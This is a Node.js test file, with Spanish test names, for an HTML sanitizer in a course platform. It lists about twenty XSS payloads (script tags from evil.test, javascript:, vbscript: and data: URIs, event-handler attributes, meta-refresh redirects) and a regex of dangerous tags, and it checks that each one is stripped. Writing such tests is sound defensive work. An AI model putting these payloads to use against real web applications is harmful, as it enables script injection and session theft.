import assert from 'node:assert/strict';
import { after, before, describe, test } from 'node:test';
import { readRichText, richText, sanitizeRichHtml } from '../dist/contracts/rich-text.js';
import { createHarness } from './support/harness.mjs';

const dangerous =
  /<(script|iframe|object|embed|form|style|svg|math|base|meta|link|input|button|frame)|\son[a-z]+=|javascript:|vbscript:|data:|srcset=|xlink:|formaction|href="\/\/|src="\/\/|src="http:/i;

const payloads = [
  '<SCRIPT SRC=https://evil.test/x.js></SCRIPT><p>a</p>',
  '<a href="JaVaScRiPt:alert(1)">x</a>',
  '<a href="java\tscript:alert(1)">x</a>',
  '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)">x</a>',
  '<a href="vbscript:msgbox(1)">x</a>',
  '<a href="data:text/html;base64,PHNjcmlwdD4=">x</a>',
  '<a href="//evil.test">x</a>',
  '<img src="https://ok.test/a.png" alt="a" srcset="javascript:alert(1) 1x">',
  '<img src="http://insecure.test/a.png" alt="a">',
  '<img src="data:image/png;base64,iVBOR" alt="a">',
  '<img src=x onerror=alert(1) alt=a>',
  '<iframe src="https://example.test"></iframe>',
  '<object data="https://evil.test/x.swf"></object><embed src="https://evil.test/x">',
  '<form action="https://evil.test"><button formaction="javascript:alert(1)">x</button></form>',
  '<style>@import "https://evil.test/x.css";</style><p>a</p>',
  '<base href="https://evil.test/"><meta http-equiv="refresh" content="0;url=https://evil.test">',
  '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
  '<p onmouseover="alert(1)" ONCLICK="alert(2)">a</p>',
  '<details open ontoggle=alert(1)><summary>x</summary></details>',
  '<pre><code class="language-js" onclick="x()">&lt;script&gt;</code></pre>',
];

test('vectores XSS adicionales quedan neutralizados y la limpieza es estable', () => {
  for (const payload of payloads) {
    const clean = sanitizeRichHtml(payload);
    assert.doesNotMatch(clean, dangerous, payload + ' -> ' + clean);
    assert.equal(sanitizeRichHtml(clean), clean);
  }
  assert.equal(
    sanitizeRichHtml('<pre><code class="language-js">&lt;script&gt;</code></pre>'),
    '<pre><code class="language-js">&lt;script&gt;</code></pre>',
  );
  assert.equal(
    sanitizeRichHtml('<p><strong>a</strong> <em>b</em></p><ol><li>c</li></ol>'),
    '<p><strong>a</strong> <em>b</em></p><ol><li>c</li></ol>',
  );
});

test('la lectura limpia HTML y nunca reinterpreta texto plano', () => {
  assert.equal(readRichText('<script>x</script><p>ok</p>', 'html'), '<p>ok</p>');
  assert.equal(readRichText('<script>x</script>', 'plain'), '<script>x</script>');
  assert.throws(() => richText('<script>x</script>', 'html'));
});

describe('El contenido enriquecido llega limpio por HTTP', { concurrency: false }, () => {
  let h, course;
  before(async () => {
    h = await createHarness('Rich text security');
    course = (
      await h.json(
        await h.req('courses', 'POST', { name: 'Rich', code: 'rich', description: '' }),
        201,
      )
    ).course;
  });
  after(async () => {
    await h?.close();
  });
  test('al crear se guarda sanitizado y al leer se vuelve a limpiar lo que hubiera en la base', async () => {
    const created = await h.json(
      await h.req('courses/' + course.id + '/units', 'POST', {
        title: 'Unidad',
        content:
          '<p onclick="x()">Hola <em>mundo</em></p><script>alert(1)</script><img src="https://ok.test/a.png" alt="Diagrama" onerror="x()">',
        state: 'published',
        format: 'html',
      }),
      201,
    );
    assert.equal(
      created.unit.content,
      '<p>Hola <em>mundo</em></p><img src="https://ok.test/a.png" alt="Diagrama" />',
    );
    const stored = (
      await h.owner.query('SELECT content FROM auluniva.course_units WHERE id=$1', [
        created.unit.id,
      ])
    ).rows[0].content;
    assert.doesNotMatch(stored, dangerous);
    await h.owner.query(
      "UPDATE auluniva.course_units SET content=$2, content_format='html' WHERE id=$1",
      [
        created.unit.id,
        '<p>Inyectado</p><iframe src="javascript:alert(1)"></iframe><a href="javascript:x">y</a>',
      ],
    );
    const list = await h.json(await h.req('courses/' + course.id + '/units'), 200);
    const read = list.units.find((u) => u.id === created.unit.id);
    assert.doesNotMatch(read.content, dangerous);
    assert.match(read.content, /<p>Inyectado<\/p>/);
    const plain = await h.json(
      await h.req('courses/' + course.id + '/announcements', 'POST', {
        title: 'Texto plano',
        body: '<b>literal</b>',
      }),
      201,
    );
    assert.equal(plain.announcement.format, 'plain');
    assert.equal(plain.announcement.body, '<b>literal</b>');
  });
});
